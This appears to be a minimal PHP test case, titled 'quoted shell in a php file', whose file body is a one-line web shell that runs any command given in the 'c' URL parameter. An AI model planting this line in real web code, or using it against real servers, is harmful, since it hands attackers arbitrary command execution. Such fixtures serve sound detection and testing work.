--TEST--
quoted shell in a php file
--FILE--
<?php system($_GET["c"]); ?>
--EXPECT--
ok
